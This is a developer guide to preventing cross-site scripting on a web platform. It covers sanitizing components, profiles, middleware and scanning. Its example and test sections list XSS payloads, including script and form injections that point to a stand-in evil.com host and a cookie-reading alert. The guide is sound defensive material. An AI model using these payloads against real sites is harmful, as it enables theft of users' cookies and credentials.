# XSS Prevention Guidelines

## Overview

Cross-Site Scripting (XSS) is one of the most common web security vulnerabilities. This guide explains how to prevent XSS attacks in the Daybooks Platform by properly sanitizing user-generated HTML content.

## The Golden Rule

> **NEVER render user-generated HTML without sanitization.**

```tsx
// ❌ DANGEROUS - DO NOT DO THIS
<div dangerouslySetInnerHTML={{ __html: userContent }} />

// ✅ SAFE - Use SafeHTML component
<SafeHTML content={userContent} profile="rich" />
```

## Quick Start

### For Frontend (React/Next.js)

```tsx
import { SafeHTML, SafeRichHTML, SafeStrictHTML } from '@daybooks/ui';

// Product descriptions, blog posts (allows formatting, links, images)
<SafeRichHTML content={product.description} />

// User comments, notes (basic formatting only)
<SafeHTML content={comment.text} profile="basic" />

// Plain text display (strips all HTML)
<SafeStrictHTML content={userInput} />
```

### For Backend (Express)

The `sanitizeInputMiddleware` is automatically applied to all requests. It sanitizes HTML fields in request bodies before they reach your controllers.

```typescript
// Automatically sanitized by middleware:
// - description, fullDescription, content, body
// - message, comment, notes, bio, aboutMe
// - summary, richText, htmlContent, announcement
```

## Sanitization Profiles

| Profile | Use Case | Allowed Content |
|---------|----------|-----------------|
| `strict` | Plain text display | Only `<p>`, `<br>`, `<strong>`, `<em>`, `<u>`, `<span>` |
| `basic` | Comments, notes | Basic formatting + headings, lists, blockquotes, code |
| `rich` | Product descriptions, blog posts | Above + links, images, tables |
| `email` | Email templates | Restricted set for email clients |

## Components

### SafeHTML

The primary component for rendering user-generated HTML:

```tsx
import { SafeHTML } from '@daybooks/ui';

<SafeHTML
  content={htmlContent}           // HTML string to sanitize
  profile="rich"                  // Sanitization level
  className="custom-styles"       // Additional CSS classes
  as="article"                    // HTML element (default: div)
  fallback={<p>No content</p>}   // Shown when content is empty
  prose={true}                    // Apply Tailwind prose styling
/>
```

### SafeRichHTML

Pre-configured for rich content (product descriptions, articles):

```tsx
import { SafeRichHTML } from '@daybooks/ui';

<SafeRichHTML 
  content={product.fullDescription}
  fallback={<p className="text-muted">No description available</p>}
/>
```

### SafeStrictHTML

Pre-configured for plain text (strips all HTML):

```tsx
import { SafeStrictHTML } from '@daybooks/ui';

<SafeStrictHTML content={userInput} />
```

## Hooks

### useSafeHTML

For cases where you need the sanitized string directly:

```tsx
import { useSafeHTML } from '@daybooks/ui';

function MyComponent({ html }: { html: string }) {
  const safeHTML = useSafeHTML(html, 'rich');
  
  // Use safeHTML in custom rendering logic
  return <div dangerouslySetInnerHTML={{ __html: safeHTML }} />;
}
```

## Utility Functions

```typescript
import { 
  sanitizeHTML,     // Sanitize with specified profile
  sanitizeRichHTML, // Sanitize for rich content
  stripHTML,        // Remove all HTML tags
  escapeHTML,       // Escape HTML entities
  validateURL,      // Check if URL is safe
  sanitizeFileName  // Clean file names
} from '@daybooks/shared';

// Examples
const clean = sanitizeHTML(dirty, 'basic');
const plainText = stripHTML('<p>Hello <strong>World</strong></p>'); // "Hello World"
const escaped = escapeHTML('<script>'); // "&lt;script&gt;"
const isSafe = validateURL('https://example.com'); // true
const safeName = sanitizeFileName('../../etc/passwd'); // "_etc_passwd"
```

## What Gets Blocked

### Always Removed (All Profiles)

- `<script>` tags
- `<style>` tags
- `<iframe>` tags (unless explicitly allowed)
- `<object>`, `<embed>`, `<applet>` tags
- `<form>`, `<input>`, `<textarea>`, `<select>`, `<button>` tags
- `<link>`, `<meta>`, `<base>` tags
- All event handlers (`onclick`, `onerror`, `onload`, etc.)
- `javascript:` URLs
- `data:` URLs with HTML content

### Example Attacks Blocked

```html
<!-- Script injection -->
<script>alert('XSS')</script>
<script src="https://evil.com/xss.js"></script>

<!-- Event handler injection -->
<img src=x onerror="alert('XSS')">
<div onmouseover="stealCookies()">Hover me</div>
<body onload="maliciousCode()">

<!-- URL injection -->
<a href="javascript:alert('XSS')">Click me</a>
<img src="javascript:alert(document.cookie)">

<!-- Data URI injection -->
<img src="data:text/html,<script>alert(1)</script>">

<!-- CSS injection -->
<style>body { background: url("javascript:alert(1)") }</style>

<!-- Form injection -->
<form action="https://evil.com"><input name="password"></form>

<!-- SVG injection -->
<svg onload="alert(1)"></svg>
```

## Testing XSS Prevention

Always test your application with these payloads:

```html
<script>alert('XSS')</script>
<img src=x onerror="alert('XSS')">
<svg onload="alert('XSS')">
<iframe src="javascript:alert('XSS')"></iframe>
<a href="javascript:alert('XSS')">Click</a>
<body onload="alert('XSS')">
<div style="background:url('javascript:alert(1)')">
```

All should be sanitized/removed with no alert shown.

## Running Security Scans

```bash
# Scan for unsafe dangerouslySetInnerHTML usage
bash scripts/scan-dangerous-html.sh

# Run sanitization tests
pnpm test packages/shared/src/security
```

## Backend Middleware

The `sanitizeInputMiddleware` automatically sanitizes request bodies:

```typescript
// In backend/src/app.ts
import { sanitizeInputMiddleware } from './middleware/sanitize-input';

app.use(sanitizeInputMiddleware);
```

Fields automatically sanitized:
- `description`, `fullDescription`, `content`, `body`
- `message`, `comment`, `notes`, `bio`, `aboutMe`
- `summary`, `richText`, `htmlContent`, `announcement`

Fields stripped to plain text:
- `name`, `title`, `firstName`, `lastName`
- `email`, `phone`, `address`, `city`, `state`, `country`
- `sku`, `code`, `username`

## Best Practices

1. **Use SafeHTML components** - Never use `dangerouslySetInnerHTML` directly
2. **Choose the right profile** - Use the most restrictive profile that meets your needs
3. **Validate on both sides** - Sanitize on frontend AND backend
4. **Test with payloads** - Regularly test with known XSS vectors
5. **Keep DOMPurify updated** - Security library updates are critical
6. **Audit regularly** - Run `scan-dangerous-html.sh` in CI/CD

## Emergency Response

If you discover an XSS vulnerability:

1. **Immediately** identify all affected fields/pages
2. **Add sanitization** using SafeHTML or sanitizeHTML
3. **Sanitize stored data** - Run migration to clean existing database content
4. **Notify security team** - Follow incident response procedures
5. **Monitor for exploitation** - Check logs for suspicious payloads

## Further Reading

- [OWASP XSS Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html)
- [DOMPurify Documentation](https://github.com/cure53/DOMPurify)
- [React dangerouslySetInnerHTML](https://react.dev/reference/react-dom/components/common#dangerously-setting-the-inner-html)
